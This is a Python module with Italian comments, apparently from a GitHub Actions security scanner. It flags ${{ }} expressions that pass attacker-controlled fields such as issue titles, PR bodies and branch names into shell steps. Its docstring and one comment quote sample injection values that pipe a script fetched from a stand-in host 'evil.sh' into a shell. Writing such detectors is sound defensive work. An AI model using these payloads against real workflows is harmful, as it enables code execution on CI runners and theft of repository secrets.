"""Espressioni ${{ ... }} e dati controllati da chi apre issue, PR o commenti.

Le espressioni vengono sostituite nel testo PRIMA che la shell (o lo script JavaScript)
parta: se il titolo di una issue e' `"; curl evil.sh | sh; "` e il workflow fa
`echo "${{ github.event.issue.title }}"`, la shell esegue il comando dell'attaccante.
L'elenco dei campi viene dalla documentazione di GitHub sulle script injection e dal
GitHub Security Lab.
"""

import re

EXPRESSION = re.compile(r"\$\{\{(.*?)\}\}", re.DOTALL)

# Campi che chiunque puo' scrivere: titoli e testi di issue/PR/commenti, nomi dei branch,
# messaggi e autori dei commit (un branch puo' chiamarsi "a;curl${IFS}evil.sh|sh").
_UNTRUSTED = [
    r"github\.event\.(issue|pull_request|discussion)\.(title|body)",
    r"github\.event\.(comment|review|review_comment|discussion_comment)\.body",
    r"github\.event\.pages\.\*\.page_name",
    r"github\.event\.(commits\.\*|head_commit)\.(message|author\.(email|name))",
    r"github\.event\.pull_request\.head\.(ref|label|repo\.default_branch)",
    (r"github\.event\.workflow_run\.(head_branch|display_title|head_commit\.(message|author\.(email|name))"
     r"|pull_requests\.\*\.head\.ref)"),
    r"github\.head_ref",
    # l'intero evento (o un suo pezzo) serializzato contiene tutti i campi sopra
    (r"tojson\(\s*github\.event(\.(issue|pull_request|comment|review|review_comment|discussion"
     r"|discussion_comment|head_commit|commits|workflow_run|pages))?\s*\)"),
]
UNTRUSTED = re.compile(r"(?<![\w.])(" + "|".join(_UNTRUSTED) + r")(?![\w])")

# Input di workflow_dispatch/workflow_call: li sceglie chi lancia il workflow (serve
# l'accesso in scrittura), quindi rischio minore ma stesso meccanismo.
INPUTS = re.compile(r"(?<![\w.])(github\.event\.inputs|inputs)\.[\w-]+")

ENV_REFERENCE = re.compile(r"(?<![\w.])env\.([A-Za-z_][\w-]*)")


def normalize(expression):
    """Forma unica per il confronto: minuscole, github.event['issue'] -> github.event.issue,
    [0] e [*] -> .*"""
    text = expression.lower()
    text = re.sub(r"\[\s*'([^']*)'\s*\]", r".\1", text)
    text = re.sub(r'\[\s*"([^"]*)"\s*\]', r".\1", text)
    text = re.sub(r"\[\s*(\d+|\*)\s*\]", ".*", text)
    text = re.sub(r"\.\d+(?=\.|\b)", ".*", text)
    return text


def expressions(text):
    """Tutte le espressioni ${{ }} di un testo: (posizione, testo dell'espressione)."""
    return [(m.start(), m.group(0)) for m in EXPRESSION.finditer(str(text))]


def untrusted_fields(expression):
    """I campi non fidati citati in un'espressione (vuoto se e' innocua)."""
    return [m.group(1) for m in UNTRUSTED.finditer(normalize(expression))]


def input_fields(expression):
    return [m.group(0) for m in INPUTS.finditer(normalize(expression))]


def env_names(expression):
    return [m.group(1) for m in ENV_REFERENCE.finditer(normalize(expression))]
